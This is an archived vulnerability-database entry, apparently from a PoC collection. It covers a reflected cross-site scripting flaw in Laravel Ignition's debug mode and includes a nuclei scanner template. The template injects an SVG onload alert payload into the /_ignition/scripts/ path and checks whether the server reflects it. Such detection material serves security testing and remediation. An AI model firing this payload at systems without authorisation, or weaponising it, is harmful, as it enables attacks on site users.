---
title: 'laravel-ignition-xss: Laravel Ignition - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: laravel
product: Laravel Ignition
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/laravel/laravel-ignition-xss.yaml
biupoc_url: https://poc.biu.life/ti/D_bWLyPPW3vuEUTQlqIigY0TPj4BjJk7OMV38v_CjByWKMq2WVMPm9WvJRNqHvKfCNMmtiCC-F9Xw8rMbdhaIMybJEA8XC7TN8DP
references:
- https://www.acunetix.com/vulnerabilities/web/laravel-ignition-reflected-cross-site-scripting/
- https://medium.com/@p.ra.dee.p_0xx01/found-bug-cross-site-scripting-xss-in-laravel-debug-mode-a91939284541
- https://github.com/Sechunt3r/laravel_templates/blob/main/laravel-ignition-xss.yaml
- https://infosecwriteups.com/a-story-about-how-i-found-xss-in-asus-cb233ce3bb9c
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/laravel/laravel-ignition-xss.yaml
- https://s4e.io/tools/laravel-ignition-cross-site-scripting
- https://blogs.cappriciosec.com/cve/162/Laravel%20Ignition's%20XSS%20Vulnerability
- https://github.com/Cappricio-Securities/laravel-ignition-Rxss
- https://www.linkedin.com/posts/cappricio-securities_laravel-ignition-cross-site-scripting-vulnerability-activity-7201131803603054593-7lJR
---

# laravel-ignition-xss: Laravel Ignition - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D_bWLyPPW3vuEUTQlqIigY0TPj4BjJk7OMV38v_CjByWKMq2WVMPm9WvJRNqHvKfCNMmtiCC-F9Xw8rMbdhaIMybJEA8XC7TN8DP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Laravel Ignition
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Laravel Ignition contains a cross-site scripting vulnerability when debug mode is enabled.

## PoC

```yaml
id: laravel-ignition-xss

info:
  name: Laravel Ignition - Cross-Site Scripting
  author: 0x_Akoko
  severity: high
  description: |
    Laravel Ignition contains a cross-site scripting vulnerability when debug mode is enabled.
  remediation: |
    Disable debug mode by setting APP_DEBUG to false.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/laravel-ignition-reflected-cross-site-scripting/
    - https://github.com/facade/ignition/issues/273
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: laravel,xss,ignition,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/_ignition/scripts/--><svg%20onload=alert(document.domain)>"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Undefined index: --><svg onload=alert(document.domain)> in file"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100bb1f9b128d6b86f975d5e95d8d6ed7f8a9db44096994c442608f767d9b7aa515022054ab90aef716f4db4bb431bcdc19962594a41b758cef820e9c78729381e1e5b6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_laravel-ignition-xss-laravel-ignition-cross-site-scripting.yaml`](../../pocs/2025/2025_laravel-ignition-xss-laravel-ignition-cross-site-scripting.yaml)


## 参考链接

- https://www.acunetix.com/vulnerabilities/web/laravel-ignition-reflected-cross-site-scripting/
- https://medium.com/@p.ra.dee.p_0xx01/found-bug-cross-site-scripting-xss-in-laravel-debug-mode-a91939284541
- https://github.com/Sechunt3r/laravel_templates/blob/main/laravel-ignition-xss.yaml
- https://infosecwriteups.com/a-story-about-how-i-found-xss-in-asus-cb233ce3bb9c
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/laravel/laravel-ignition-xss.yaml
- https://s4e.io/tools/laravel-ignition-cross-site-scripting
- https://blogs.cappriciosec.com/cve/162/Laravel%20Ignition's%20XSS%20Vulnerability
- https://github.com/Cappricio-Securities/laravel-ignition-Rxss
- https://www.linkedin.com/posts/cappricio-securities_laravel-ignition-cross-site-scripting-vulnerability-activity-7201131803603054593-7lJR
